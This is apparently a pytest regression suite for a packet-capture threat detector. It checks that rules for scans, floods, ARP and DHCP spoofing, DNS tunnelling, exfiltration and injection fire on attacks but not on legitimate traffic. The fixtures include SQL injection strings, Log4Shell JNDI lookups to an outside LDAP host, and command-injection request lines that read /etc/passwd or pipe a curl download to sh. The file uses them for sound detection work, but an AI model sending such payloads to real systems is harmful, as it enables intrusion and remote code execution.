# tests/test_audit_regressions.py
"""
Bağımsız denetimde bulunan hatalar: kaçırılan saldırılar ve meşru trafiği suçlayan kurallar.

Her saldırı testinin yanında, aynı kuralı susması gereken meşru trafik de sınanır.
"""
import random
import string
import zlib
from dataclasses import replace
from types import SimpleNamespace

import pytest
from scapy.all import ARP, GRE, IP, TCP, UDP, Ether, IPv6, PcapWriter, Raw, wrpcap

import config
from modules.app_layer.arp import ArpMessage
from modules.app_layer.dhcp import DhcpMessage
from modules.app_layer.dns_header import DnsHeader
from modules.app_layer.ftp import LoginCommand
from modules.app_layer.http import HttpMessage, read_http
from modules.app_layer.http_streams import HTTP
from modules.app_layer.message_streams import MessageAssembler
from modules.app_layer.tls import CertificateInfo
from modules.exporters.csv_exporter import _defuse_formula
from modules.models import AnalysisDetails, PacketInfo, ThreatSeverity
from modules.parser import PCAPParser
from modules.presentation import format_risk_level
from modules.rules.bad_certificate import _date_problems
from modules.rules.context import DetectionContext
from modules.threat_detector import ThreatDetector

T0 = 1_700_000_000.0
CLIENT, SERVER, OUTSIDE = "192.168.1.10", "192.168.1.20", "93.184.216.34"
ETHER = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")


def _packet(offset, src, sport, dst, dport, flags=None, protocol="TCP", **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": ":" in src,
        "network_protocol": "IPv6" if ":" in src else "IPv4", "transport_protocol": protocol,
        "application_protocol": None, "length": 100, "src_port": sport, "dst_port": dport, "tcp_flags": flags,
    }
    return PacketInfo(**(fields | overrides))


def _session(offset, src, sport, dst, dport, down=0, up=0) -> list[PacketInfo]:
    """El sıkışan, iki yönde veri taşıyan ve kapanan bağlantı."""
    there, back = (src, sport, dst, dport), (dst, dport, src, sport)
    return [
        _packet(offset, *there, "S"), _packet(offset + 0.001, *back, "SA"), _packet(offset + 0.002, *there, "A"),
        _packet(offset + 0.003, *there, "PA", length=100 + up), _packet(offset + 0.004, *back, "PA", length=100 + down),
        _packet(offset + 0.005, *there, "FA"), _packet(offset + 0.006, *back, "FA"),
    ]


def _udp(offset, src, sport, dst, dport, **overrides) -> PacketInfo:
    return _packet(offset, src, sport, dst, dport, protocol="UDP", **overrides)


def _icmp(offset, src, dst, kind, protocol="ICMP") -> PacketInfo:
    return _packet(offset, src, None, dst, None, protocol=protocol, icmp_type=kind)


def _found(packets, rule_id) -> list:
    return [f for f in ThreatDetector().detect(packets) if f.rule_id == rule_id]


def _severities(packets, rule_id) -> list[ThreatSeverity]:
    return [f.severity for f in _found(packets, rule_id)]


def _spoofed(i: int) -> str:
    return f"{11 + i % 80}.{i // 80 % 250}.3.{1 + i % 250}"


# --- Ayrıştırma ve delil notları ---


def _parse(tmp_path, packets, linktype=None):
    path = tmp_path / "a.pcap"
    if linktype is None:
        wrpcap(str(path), packets)
    else:
        with PcapWriter(str(path), linktype=1) as writer:
            writer.write_header(None)
            for raw in packets:
                writer.write_packet(raw, sec=int(T0), usec=0)
        data = path.read_bytes()  # Scapy 0 (BSD loopback) türünü yazamıyor
        path.write_bytes(data[:20] + linktype.to_bytes(4, "little") + data[24:])
    parser = PCAPParser(path)
    return parser.parse(), parser.capture_notes


def test_arp_with_foreign_protocol_type_has_no_address(tmp_path):
    """Adresi ham bayt olarak dönen tek ARP paketi bütün raporu çökertiyordu."""
    foreign = ARP(ptype=0x86DD, plen=4, psrc=b"\x01\x02\x03\x04", pdst=b"\x05\x06\x07\x08")
    [packet], _ = _parse(tmp_path, [ETHER / foreign])
    assert (packet.src_ip, packet.dst_ip, packet.network_protocol) == (None, None, "ARP")


@pytest.mark.parametrize("family", [24, 28, 30])
def test_bsd_loopback_ipv6_is_read(tmp_path, family):
    raw = family.to_bytes(4, "little") + bytes(IPv6(src="::1", dst="::1") / TCP(sport=1, dport=2))
    [packet], notes = _parse(tmp_path, [raw], linktype=0)
    assert (packet.src_ip, packet.dst_port, notes) == ("::1", 2, [])


def test_unreadable_traffic_is_reported_not_called_clean(tmp_path):
    _, notes = _parse(tmp_path, [b"\x99" * 40] * 3, linktype=147)
    assert ["3 / 3 paketin ağ katmanı okunamadı" in note for note in notes] == [True]
    # Ağın kendi çerçeveleri (LLDP) IP taşımaz; eksiklik değildir.
    _, notes = _parse(tmp_path, [Ether(type=0x88CC) / Raw(b"x" * 40)])
    assert notes == []


def test_capture_notes_mark_the_risk_level_incomplete():
    assert format_risk_level("TEMİZ", AnalysisDetails()) == "TEMİZ"
    assert format_risk_level("TEMİZ", AnalysisDetails(), ["not"]) == "TEMİZ (analiz eksik)"


def test_tunnelled_and_snapped_packets_leave_notes(tmp_path):
    inner = IP(src="10.0.0.1", dst="10.0.0.2") / TCP()
    _, notes = _parse(tmp_path, [ETHER / IP(src="1.1.1.1", dst="2.2.2.2") / GRE() / inner])
    assert len(notes) == 1 and "tünelin içindeki" in notes[0]

    path = tmp_path / "b.pcap"
    with PcapWriter(str(path), linktype=1) as writer:
        writer.write_header(None)
        writer.write_packet(bytes(ETHER / inner)[:54], sec=int(T0), usec=0, wirelen=1500)
    parser = PCAPParser(path)
    parser.parse()
    assert len(parser.capture_notes) == 1 and "kırpılmış" in parser.capture_notes[0]


def test_icmp_error_quoting_a_packet_is_not_a_tunnel(tmp_path):
    from scapy.all import ICMP
    quoted = IP(src="10.0.0.1", dst="10.0.0.2") / UDP(sport=1, dport=2)
    _, notes = _parse(tmp_path, [ETHER / IP(src="10.0.0.2", dst="10.0.0.1") / ICMP(type=3, code=3) / quoted])
    assert notes == []


def test_damaged_gzip_keeps_what_was_read(tmp_path):
    path = tmp_path / "a.pcap"
    noise = random.Random(1)
    wrpcap(str(path), [ETHER / IP() / UDP(sport=i, dport=9) / Raw(noise.randbytes(1000)) for i in range(500)])
    packer = zlib.compressobj(wbits=31)
    half = packer.compress(path.read_bytes()[:400_000]) + packer.flush(zlib.Z_FULL_FLUSH)
    path.write_bytes(half + b"\xff" * 50)  # geçersiz sıkıştırma bloğu
    parser = PCAPParser(path)
    assert 10 < len(parser.parse()) < 400
    assert "kesik" in parser.capture_notes[0]


def test_record_header_without_data_is_not_a_packet(tmp_path):
    path = tmp_path / "a.pcap"
    wrpcap(str(path), [ETHER / IP() / UDP()] * 3)
    size = (path.stat().st_size - 24) // 3
    path.write_bytes(path.read_bytes()[:24 + 2 * size + 16])
    parser = PCAPParser(path)
    assert len(parser.parse()) == 2
    assert "kesik" in parser.capture_notes[0]


def test_cap_extension_is_accepted(tmp_path):
    path = tmp_path / "a.cap"
    wrpcap(str(path), [ETHER / IP() / UDP()])
    assert len(PCAPParser(path).parse()) == 1


# --- Taramalar ---


def test_passive_ftp_is_not_a_scan_but_open_ports_do_not_hide_one():
    transfers = [p for i in range(25) for p in _session(i, CLIENT, 40000 + i, SERVER, 50000 + i, down=5000)]
    assert not {"SEC-PORT-SCAN-001", "SEC-SYN-SCAN-001"} & {f.rule_id for f in ThreatDetector().detect(transfers)}
    refused = [_packet(i + 0.5, CLIENT, 45000 + i, SERVER, 100 + i, "S") for i in range(30)]
    assert _found(transfers + refused, "SEC-SYN-SCAN-001")


def test_traceroute_is_not_a_scan_but_other_udp_ports_are():
    def probes(first):
        return [_udp(i * 0.1, CLIENT, 40000, OUTSIDE, first + i) for i in range(40)]
    traceroute = probes(config.TRACEROUTE_UDP_FIRST_PORT)
    assert not _found([*traceroute, _icmp(0.05, "192.168.1.1", CLIENT, 11)], "SEC-PORT-SCAN-001")
    assert _severities(traceroute, "SEC-PORT-SCAN-001") == [ThreatSeverity.LOW]
    assert _found(probes(1000), "SEC-PORT-SCAN-001")


def test_udp_scan_from_a_service_port_needs_refused_sequential_ports():
    """`nmap -g 53`: kaynak port 53 olsa da akışı tarayan başlatır."""
    scan = [_udp(i * 0.1, OUTSIDE, 53, SERVER, 40000 + i) for i in range(30)]
    unreachable = [_icmp(i * 0.1 + 0.01, SERVER, OUTSIDE, 3) for i in range(30)]
    assert _found(scan + unreachable, "SEC-PORT-SCAN-001")
    # Ret yoksa bunlar yakalanmamış sorguların yanıtları olabilir; portlar rastgeleyse geç kalmış yanıtlardır.
    assert _severities(scan, "SEC-PORT-SCAN-001") == [ThreatSeverity.LOW]
    late = [_udp(i * 0.1, OUTSIDE, 53, SERVER, 33000 + i * 977) for i in range(30)]
    assert not _found(late, "SEC-PORT-SCAN-001")
    assert not _found([replace(p, dns_is_response=True) for p in late] + unreachable, "SEC-PORT-SCAN-001")
    # Saatler içinde bütün aralık dolsa da aynı anda gelen portlar dağınıktır.
    crowded = [_udp(i * 2.5, OUTSIDE, 53, SERVER, 33000 + i * 977 % 1000) for i in range(1000)]
    refused = [_icmp(i * 2.5 + 0.01, SERVER, OUTSIDE, 3) for i in range(1000)]
    assert not _found(crowded + refused, "SEC-PORT-SCAN-001")


# --- Seller ---


def test_busy_web_server_is_not_a_syn_flood():
    busy = [p for i in range(700) for p in _session(i * 0.01, _spoofed(i), 1024 + i, SERVER, 80)]
    assert not _found(busy, "SEC-SYN-FLOOD-001")
    # Sunucu ayakta olsa da istemcinin sürdürmediği bağlantılar seldir.
    half_open = [p for i in range(700) for p in _session(i * 0.01, _spoofed(i), 1024 + i, SERVER, 80)[:2]]
    assert _found(half_open, "SEC-SYN-FLOOD-001")


def test_syn_flood_across_ports_needs_many_sources():
    def flood(sources):
        return [_packet(i * 0.01, _spoofed(i % sources), 1024 + i, SERVER, 1 + i, "S") for i in range(800)]
    [finding] = _found(flood(800), "SEC-SYN-FLOOD-001")
    assert finding.source == "VARIOUS" and "target_port" not in finding.evidence
    assert finding.evidence["distinct_port_count"] == 800
    assert not _found(flood(config.SPOOFED_FLOOD_MIN_SOURCES - 1), "SEC-SYN-FLOOD-001")


def test_forged_acks_do_not_hide_a_syn_flood():
    packets = [
        _packet(i * 0.01 + d, _spoofed(i), 1024 + i, SERVER, 80, f)
        for i in range(700) for d, f in ((0, "S"), (0.001, "A"), (0.002, "A"), (0.003, "A"))
    ]
    assert _found(packets, "SEC-SYN-FLOOD-001")


@pytest.mark.parametrize("kind", [8, 0], ids=["sahte kaynak", "smurf"])
def test_icmp_flood_from_many_sources(kind):
    flood = [_icmp(i * 0.01, _spoofed(i), SERVER, kind) for i in range(900)]
    [finding] = _found(flood, "SEC-ICMP-FLOOD-001")
    assert (finding.source, finding.destination) == ("VARIOUS", SERVER)
    # Az sayıda kaynağın toplamı sahte kaynaklı sel değildir.
    few = [_icmp(i * 0.01, _spoofed(i % (config.SPOOFED_FLOOD_MIN_SOURCES - 1)), SERVER, kind) for i in range(900)]
    assert not _found(few, "SEC-ICMP-FLOOD-001")
    # Kendi sorduğu yüzlerce makinenin yanıtı sel değildir.
    asked = [_icmp(i * 0.01 - 0.005, SERVER, _spoofed(i), 8) for i in range(900)]
    assert kind == 8 or not _found(flood + asked, "SEC-ICMP-FLOOD-001")


def test_large_ping_fragments_count_as_one_message():
    ping = [_icmp(i, CLIENT, SERVER, 8) for i in range(12)]
    pieces = [_icmp(i + j * 0.001, CLIENT, SERVER, None) for i in range(12) for j in range(43)]
    assert not _found(ping + pieces, "SEC-ICMP-FLOOD-001")
    # Başları olmayan parçalar bir ping'le açıklanamaz.
    assert _found(ping[:1] + pieces, "SEC-ICMP-FLOOD-001")


@pytest.mark.parametrize("kind", [3, 5])
def test_busy_victim_does_not_hide_an_icmp_error_flood(kind):
    flood = [_icmp(i * 0.01, OUTSIDE, SERVER, kind) for i in range(900)]
    ongoing = [_packet(i * 0.01, SERVER, 443, "8.8.4.4", 40000, "A") for i in range(6000)]
    assert _found(flood + ongoing, "SEC-ICMP-FLOOD-001")
    attempts = [_packet(i * 0.01, SERVER, 1024 + i, "8.8.4.4", 81, "S") for i in range(900)]
    assert not _found(flood + attempts, "SEC-ICMP-FLOOD-001")


def test_talking_client_does_not_hide_a_udp_flood():
    flood = [_udp(i * 0.001, _spoofed(i), 5000, SERVER, 9999) for i in range(9000)]
    talk = [p for i in range(300) for p in (
        _udp(i * 0.03, OUTSIDE, 4444, SERVER, 443), _udp(i * 0.03 + 0.001, SERVER, 443, OUTSIDE, 4444))]
    [finding] = _found(flood + talk, "SEC-UDP-FLOOD-001")
    assert finding.severity is ThreatSeverity.MEDIUM and OUTSIDE not in finding.evidence["sampled_sources"]


def test_one_way_services_stay_low():
    def stream(count, dport, step=0.004):
        return [_udp(i * step, OUTSIDE, 20000, SERVER, dport) for i in range(count)]
    syslog = [_udp(i * 0.008, f"192.168.1.{30 + i % 40}", 514, SERVER, 514) for i in range(1200)]
    rule = "SEC-UDP-FLOOD-001"
    assert _severities(syslog, rule) == [ThreatSeverity.LOW]
    assert _severities(stream(2000, 30000), rule) == [ThreatSeverity.LOW]
    scattered = [_udp(i * 0.004, OUTSIDE, 20000, SERVER, 30000 + i % 7) for i in range(2000)]
    assert _severities(scattered, rule) == [ThreatSeverity.MEDIUM]
    assert _severities(stream(config.UDP_ONE_WAY_PACKET_LIMIT, 30000, 0.001), rule) == [ThreatSeverity.MEDIUM]


@pytest.mark.parametrize(("flags", "name"), [("F", "FIN"), ("PU", "Geçersiz bayrak"), ("SF", "FIN")])
def test_odd_flag_floods_are_seen(flags, name):
    packets = [_packet(i * 0.01, _spoofed(i), 1024 + i, SERVER, 80, flags) for i in range(800)]
    [finding] = _found(packets, "SEC-TCP-FLOOD-001")
    assert name in finding.title


def test_amplification_counts_fragments():
    def replies(fragments):
        first = [_udp(i * 0.01, f"93.184.{i}.1", 53, SERVER, 40000, length=1500) for i in range(12)]
        rest = [_udp(i * 0.01 + 0.001, f"93.184.{i}.1", None, SERVER, None, length=1500)
                for i in range(12) for _ in range(fragments)]
        return first + rest
    assert not _found(replies(0), "SEC-AMPLIFICATION-001")
    [finding] = _found(replies(3), "SEC-AMPLIFICATION-001")
    assert finding.evidence["total_bytes"] == 12 * 4 * 1500


# --- Veri sızdırma ---


def _transfer(src, sport, dst, dport, opener=None):
    size = config.EXFILTRATION_THRESHOLD // 50 + 1
    data = [_packet(i, src, sport, dst, dport, "PA", length=size) for i in range(50)]
    return ([_packet(-1, *opener, "S")] if opener else []) + data


def test_serving_an_outside_client_is_not_exfiltration():
    rule, served = "SEC-EXFIL-001", (SERVER, 8443, OUTSIDE, 40000)
    assert _severities(_transfer(*served, opener=(OUTSIDE, 40000, SERVER, 8443)), rule) == [ThreatSeverity.LOW]
    # Başlangıcı görülmeyen bağlantıda servis portu sunucuyu gösterir.
    assert _severities(_transfer(SERVER, 443, OUTSIDE, 40000), rule) == [ThreatSeverity.LOW]
    upload = (CLIENT, 443, OUTSIDE, 40000)
    assert _severities(_transfer(*upload, opener=upload), rule) == [ThreatSeverity.CRITICAL]
    # FTP'nin etkin kipinde veri bağlantısını karşı taraf 20. porttan açar.
    active = _transfer(CLIENT, 50000, OUTSIDE, 20, opener=(OUTSIDE, 20, CLIENT, 50000))
    assert _severities(active, rule) == [ThreatSeverity.CRITICAL]


# --- Akışlar ---


def test_flow_is_established_with_equal_timestamps_and_in_one_way_captures():
    there, back = (CLIENT, 40000, SERVER, 22), (SERVER, 22, CLIENT, 40000)
    [flow] = DetectionContext([_packet(0, *back, "SA"), _packet(0, *there, "S"), _packet(0, *there, "A")]).flows
    assert flow.saw_start and flow.established and (flow.src_ip, flow.dst_port) == (CLIENT, 22)
    one_way = [_packet(i, *there, f) for i, f in enumerate(("S", "A", "PA"))]
    assert DetectionContext(one_way).flows[0].established
    assert not DetectionContext([_packet(i, *there, "S") for i in range(3)]).flows[0].established
    # İstemciye başka TCP paketi geliyorsa kayıt iki yönlüdür ve sunucu gerçekten susmuştur.
    heard = _packet(5, OUTSIDE, 80, CLIENT, 41000, "PA")
    assert not DetectionContext([*one_way, heard]).flows[0].established


# --- ARP, DHCP, ad çözme ---

GATEWAY_IP, GATEWAY_MAC = "192.168.1.1", "02:11:11:11:11:11"
ATTACKER_MAC, VICTIM_MAC = "02:66:66:66:66:66", "02:22:22:22:22:22"


def _arp(offset, mac, ip, target_ip, reply=True):
    app = ArpMessage(reply, mac, ip, "00:00:00:00:00:00", target_ip, ip == target_ip)
    return _packet(offset, ip, None, target_ip, None, protocol=None, network_protocol="ARP", app=app)


ASKING = [_arp(0, VICTIM_MAC, CLIENT, "192.168.1.250", reply=False)]
ARP_RULE = "SEC-ARP-SPOOF-001"


def test_one_way_arp_poisoning_is_seen():
    owner = [*ASKING, _arp(0, GATEWAY_MAC, GATEWAY_IP, CLIENT)]
    count = config.ARP_SPOOF_MIN_UNSOLICITED
    attack = [_arp(2 + i * 2, ATTACKER_MAC, GATEWAY_IP, CLIENT) for i in range(count)]
    [finding] = _found(owner + attack, ARP_RULE)
    assert (finding.severity, finding.source) == (ThreatSeverity.MEDIUM, ATTACKER_MAC)
    assert _found(owner + attack[:-1], ARP_RULE) == []
    # Adresini savunan gerçek sahip suçlanmaz; saldırgan onu bir kez almış olsa bile.
    defence = [_arp(5 + i * 2, GATEWAY_MAC, GATEWAY_IP, CLIENT) for i in range(count)]
    assert _found([*owner, attack[0], *defence], ARP_RULE) == []
    # Sorulan soruya verilen yanıt sahtecilik izi değildir (yedek yönlendirici).
    solicited = [p for i in range(count) for p in (
        _arp(2 + i * 2, VICTIM_MAC, CLIENT, GATEWAY_IP, reply=False), attack[i])]
    assert _found(owner + solicited, ARP_RULE) == []


def test_arp_poisoning_already_running_is_seen():
    attack = [_arp(1, ATTACKER_MAC, GATEWAY_IP, CLIENT), _arp(1.1, ATTACKER_MAC, CLIENT, GATEWAY_IP)]
    [finding] = _found(ASKING + attack, ARP_RULE)
    assert finding.severity is ThreatSeverity.HIGH
    assert finding.evidence["claimed_ips"] == [GATEWAY_IP, CLIENT]
    # Yalnız yanıtları gören kayıtta her yanıt sorulmamış görünür.
    assert _found(attack, ARP_RULE) == []


def test_machine_asking_for_the_address_it_claimed():
    claim, question = _arp(1, ATTACKER_MAC, GATEWAY_IP, CLIENT, False), _arp(9, ATTACKER_MAC, SERVER, GATEWAY_IP, False)
    [finding] = _found([claim, question], ARP_RULE)
    assert finding.severity is ThreatSeverity.MEDIUM
    # Adres arada başka makineye geçtiyse eski sahibin sorması olağandır.
    assert _found([claim, _arp(5, GATEWAY_MAC, GATEWAY_IP, CLIENT), question], ARP_RULE) == []


def _offer(offset, router, src, server_id=GATEWAY_IP, transaction=1):
    message = DhcpMessage("OFFER", transaction, VICTIM_MAC, "192.168.1.77", server_id, None, router, (), "")
    return _udp(offset, src, 67, "255.255.255.255", 68, app=message)


def test_dhcp_server_identity_theft():
    real = _offer(0, GATEWAY_IP, GATEWAY_IP)
    [finding] = _found([real, _offer(0.1, "192.168.1.66", "192.168.1.66")], "SEC-ROGUE-DHCP-001")
    assert finding.severity is ThreatSeverity.HIGH
    assert _found([real, _offer(0.1, GATEWAY_IP, GATEWAY_IP)], "SEC-ROGUE-DHCP-001") == []
    assert _found([real, _offer(0.1, "192.168.1.66", GATEWAY_IP, transaction=2)], "SEC-ROGUE-DHCP-001") == []


def _name_reply(offset, name, port, dst, src="192.168.1.66", ips=None):
    header = DnsHeader(0, True, 0, name, 1, name, (src,) if ips is None else ips, 30)
    return _udp(offset, src, port, dst, port, app=header)


def test_wpad_and_mdns_poisoning():
    rule, victims = "SEC-LLMNR-POISON-001", config.NAME_POISON_WPAD_VICTIMS

    def wpad(count, name="wpad"):
        return [_name_reply(i, name, 5355, f"192.168.1.{100 + i}") for i in range(count)]
    assert _severities(wpad(victims), rule) == [ThreatSeverity.MEDIUM]
    # Başka bir makineyi gösteren yanıt (WINS sunucusu) ağın gerçek vekili olabilir.
    elsewhere = [_name_reply(i, "wpad", 5355, f"192.168.1.{100 + i}", ips=(SERVER,)) for i in range(victims)]
    assert _found(elsewhere, rule) == []
    assert _found(wpad(victims - 1), rule) == _found(wpad(30, "yazici"), rule) == []

    def mdns(count):
        return [_name_reply(i, f"sunucu{i}.local", 5353, "224.0.0.251") for i in range(count)]
    limit = config.NAME_POISON_MDNS_NAME_THRESHOLD
    assert _severities(mdns(limit), rule) == [ThreatSeverity.MEDIUM]
    assert _found(mdns(limit - 1), rule) == []


def test_name_reply_without_an_address_claims_nothing():
    assert _found([_name_reply(i, f"ad{i}", 5355, CLIENT, ips=()) for i in range(20)], "SEC-LLMNR-POISON-001") == []


# --- DNS ---


def _queries(names, kind="A"):
    return [
        _udp(i * 0.5, CLIENT, 40000 + i, "8.8.8.8", 53, application_protocol="DNS", dns_query_name=name,
             dns_query_type=kind)
        for i, name in enumerate(names)
    ]


def _hex(i, length):
    return f"{i * 0x9E3779B97F4A7C15 % (1 << 64):016x}" * 8 if length > 128 else (
        f"{(i + 1) * 0x9E3779B97F4A7C15F39CC0605CEDC835 % (1 << 128):032x}" * 4)[:length]


@pytest.mark.parametrize("name", [
    lambda i: f"ec2-52-{i}-{i * 3 % 250}-17.eu-west-1.compute.amazonaws.com",
    lambda i: ".".join(_hex(i, 32)) + ".zen.karaliste.org",
    lambda i: f"a{_hex(i, 32)}.profile.mia50.cloudfront.net",
    lambda i: f"stacker-vault-prr{i}.bdns.corp.firma.com",
], ids=["ec2", "dnsbl6", "cloudfront", "okunur"])
def test_long_ordinary_names_are_not_a_tunnel(name):
    assert _found(_queries([name(i) for i in range(50)]), "SEC-DNS-TUNNEL-001") == []


def test_digest_lookups_are_low_but_longer_data_is_critical():
    rule = "SEC-DNS-TUNNEL-001"
    assert _severities(_queries([f"{_hex(i, 32)}.h.av.com" for i in range(50)]), rule) == [ThreatSeverity.LOW]
    assert _severities(_queries([f"{_hex(i, 60)}.h.av.com" for i in range(50)]), rule) == [ThreatSeverity.CRITICAL]
    digests = _queries([f"{_hex(i, 32)}.h.av.com" for i in range(50)], "TXT")
    assert _severities(digests, rule) == [ThreatSeverity.CRITICAL]


def test_dnscat2_without_a_domain_is_one_tunnel():
    [finding] = _found(_queries([f"dnscat.{_hex(i, 60)}.{_hex(i + 99, 30)}1" for i in range(50)]), "SEC-DNS-TUNNEL-001")
    assert finding.severity is ThreatSeverity.CRITICAL
    assert finding.evidence["query_count"] == 50


# --- HTTP birleştirme ---

FORM = b"user=ahmet&password=Gizli99&id=1' UNION SELECT 1,2-- "
HEAD = b"POST /giris HTTP/1.1\r\nHost: site.com\r\nContent-Length: %d\r\n\r\n" % len(FORM)
WHOLE = read_http(HEAD + FORM)


def _assemble(*segments):
    """(sıra no, bayt) parçalarını besler; konum -> mesaj döner."""
    assembler, messages = MessageAssembler((HTTP,)), {}
    for position, (sequence, payload) in enumerate(segments):
        assembler.position = position
        _, message = assembler.feed("k", sequence, payload)
        if message is not None:
            messages[position] = message
    return messages | dict(assembler.settle(messages.get))


@pytest.mark.parametrize("cut", [1, 3, 12, 40, len(HEAD), len(HEAD) + 20])
@pytest.mark.parametrize("start", [1, (1 << 32) - 5], ids=["", "sıra no taşması"])
def test_split_request_equals_the_whole_one(cut, start):
    data = HEAD + FORM
    assert _assemble((start, data[:cut]), ((start + cut) % (1 << 32), data[cut:])) == {0: WHOLE}


def test_out_of_order_and_repeated_segments():
    data = HEAD + FORM
    a, b, c = (1, data[:30]), (31, data[30:90]), (91, data[90:])
    assert _assemble(a, c, b) == _assemble(a, a, b, b, c) == {0: WHOLE}
    # Tamamlanan isteğin yeniden iletilen başlığı yarım bir ikinci istek üretmez.
    assert _assemble(a, b, c, a) == {0: WHOLE}


def test_unfinished_request_keeps_what_arrived():
    [message] = _assemble((1, HEAD), (1 + len(HEAD), FORM[:27])).values()
    assert message.body_start == "user=ahmet&password=***"


def test_response_signature_in_the_next_segment():
    head = b"HTTP/1.1 200 OK\r\nContent-Length: 5000\r\n\r\n"
    [message] = _assemble((1, head), (1 + len(head), b"MZ\x90\x00\x03\x00\x00\x00" + b"x" * 500)).values()
    assert message.body_magic == b"MZ\x90\x00\x03\x00\x00\x00"
    # HEAD yanıtının gövdesi hiç gelmez; ardındaki yanıt onun gövdesi sayılmaz.
    messages = _assemble((1, head), (1 + len(head), head + b"MZ345678"))
    assert [m.body_magic for m in messages.values()] == [b"", b"MZ345678"]


def test_other_protocols_are_released():
    assembler = MessageAssembler((HTTP,))
    for sequence, byte in enumerate(b"PASSWORD=not http at all, really"):
        assembler.feed("k", sequence, bytes([byte]))
    assert not assembler.tracked and not list(assembler.settle(lambda _position: None))


def test_split_attack_reaches_the_rules_with_its_own_time(tmp_path):
    def segment(payload, sequence, flags="PA"):
        return ETHER / IP(src=CLIENT, dst=OUTSIDE) / TCP(sport=40000, dport=80, flags=flags, seq=sequence) / payload
    packets = [segment(HEAD, 1), segment(FORM, 1 + len(HEAD))]
    for i, packet in enumerate(packets):
        packet.time = T0 + i
    parsed, _ = _parse(tmp_path, packets)
    assert (parsed[0].app, parsed[1].app) == (WHOLE, None)
    [finding] = _found(parsed, "SEC-SQLI-001")
    assert finding.timestamp == T0
    assert _found(parsed, "SEC-CLEARTEXT-CRED-001")


# --- Başlıklar ve maskeleme ---


def _request(line="GET /u HTTP/1.1", headers="") -> list[PacketInfo]:
    message = read_http(f"{line}\r\nHost: site.com\r\n{headers}\r\n".encode())
    return [_packet(0, CLIENT, 40000, OUTSIDE, 80, "PA", app=message)]


@pytest.mark.parametrize(("header", "rule"), [
    ("Cookie: renk=mavi; id=x%27%20UNION%20SELECT%201%2C2--%20", "SEC-SQLI-001"),
    ("X-Forwarded-For: 1' OR '1'='1", "SEC-SQLI-001"),
    ("Referer: http://a/?id=1' UNION SELECT 1,2--", "SEC-SQLI-001"),
    ("X-Api-Version: ${jndi:ldap://45.1.1.1:1389/a}", "SEC-LOG4SHELL-001"),
    ("Referer: ${${env:NaN:-j}ndi${env:NaN:-:}ldap://45.1.1.1/a}", "SEC-LOG4SHELL-001"),
])
def test_attack_in_other_headers(header, rule):
    assert _found(_request(headers=header + "\r\n"), rule)


def test_ordinary_headers_are_not_stored():
    headers = (
        "Cookie: oturum=Gz7Kq9XwTr; _ga=GA1.2.3; utmcsr=google|utmccn=(organic)\r\n"
        "Referer: http://a/?q=salt and pepper\r\nX-Forwarded-For: 10.0.0.1\r\nX-Jeton: Gz7Kq9XwTr\r\n"
    )
    assert _request(headers=headers)[0].app.suspect_headers == ()
    # Saldırı taşıyan çerezin yanındaki oturum anahtarı da saklanmaz.
    [message] = [p.app for p in _request(headers="Cookie: oturum=Gz7Kq9XwTr; id=1' OR 1=1--\r\n")]
    assert message.suspect_headers == (("cookie", "id=1' OR 1=1--"),)


SECRET = "Gz7Kq9XwTr"


@pytest.mark.parametrize("line", [
    f"GET /a;jsessionid={SECRET}?id=1'%20UNION%20SELECT%201-- HTTP/1.1",
    f"GET /sifre-reset/{SECRET}?id=1'%20UNION%20SELECT%201-- HTTP/1.1",
    f"GET /c?c=1;mysql%20-uroot%20-p{SECRET}%20;cat%20/etc/passwd HTTP/1.1",
    f"GET /c?c=1;curl%20-u%20ali:{SECRET}%20http://x/a|sh HTTP/1.1",
    f"GET /c?c=1;mysql%20-uroot%20%2Dp{SECRET}%20;cat%20/etc/passwd HTTP/1.1",
    f"GET /c?c=1;mysql%2520-uroot%2520-p{SECRET}%2520;cat%2520/etc/passwd HTTP/1.1",
])
def test_secrets_do_not_reach_the_evidence(line):
    findings = ThreatDetector().detect(_request(line))
    assert any(f.evidence.get("sampled_requests") for f in findings)
    assert SECRET not in str(findings)


def test_secret_in_xml_attribute_and_user_agent():
    body = f'<param name="password" value="{SECRET}"/>'
    message = read_http(f"POST /a HTTP/1.1\r\nUser-Agent: x token={SECRET}\r\n\r\n{body}".encode())
    assert SECRET not in str(message) and message.has_credentials


# --- Oturum denemeleri ---


# 143 ve 445 burada yoktur: orada bağlantı değil ret yanıtı sayılır (tests/test_audit2_rules.py).
@pytest.mark.parametrize("port", [110, 2222])
def test_logins_on_more_services(port):
    count = config.LOGIN_BURST_CONNECTION_THRESHOLD
    attempts = [p for i in range(count) for p in _session(i, OUTSIDE, 40000 + i, SERVER, port)]
    assert _found(attempts, "SEC-LOGIN-BURST-001")
    assert not _found(attempts[:-7], "SEC-LOGIN-BURST-001")


def test_many_passwords_in_one_connection():
    def tries(count):
        return [_packet(i, OUTSIDE, 40000, SERVER, 21, "PA", app=LoginCommand()) for i in range(count)]
    limit = config.LOGIN_BURST_CONNECTION_THRESHOLD
    [finding] = _found(tries(limit), "SEC-LOGIN-BURST-001")
    assert (finding.evidence["attempt_count"], finding.evidence["connection_count"]) == (limit, 1)
    assert not _found(tries(limit - 1), "SEC-LOGIN-BURST-001")


# --- Küçük düzeltmeler ---


def test_relative_time_capture_has_no_certificate_date_problem():
    certificate = CertificateInfo("a", "b", False, int(T0), int(T0) + 86_400)
    assert _date_problems(certificate, 12.0) == []
    assert _date_problems(certificate, T0 - 40 * 86_400)


def test_csv_cells_have_no_terminal_codes():
    assert _defuse_formula("a\x1b[31m\x07b") == "a\\x1b[31m\\x07b"
    assert _defuse_formula("satır\nsonu") == "satır\nsonu"


# --- Denetimin bozma sınamalarında testsiz çıkan yerler ---


def test_beacon_interval_is_measured_from_connection_starts():
    from modules.rules.beaconing import _start_times
    flows = [SimpleNamespace(first_seen=t, last_seen=t + 50) for t in (0.0, 0.2, 60.0)]
    assert _start_times(flows) == [0.0, 60.0]


def test_plain_ack_after_an_unseen_syn_is_not_an_answer():
    from modules.rules.connections import _collect_syn_ack_times
    assert not _collect_syn_ack_times([_packet(0, SERVER, 80, CLIENT, 40000, "A")])
    assert _collect_syn_ack_times([_packet(0, SERVER, 80, CLIENT, 40000, "SA")])


def test_dga_limits_are_exact(monkeypatch):
    from modules.rules.dns_names import looks_generated
    label = "x3k9qz7w" + string.ascii_lowercase[1:5]
    monkeypatch.setattr(config, "DGA_MIN_LABEL_LENGTH", len(label))
    assert looks_generated(label)
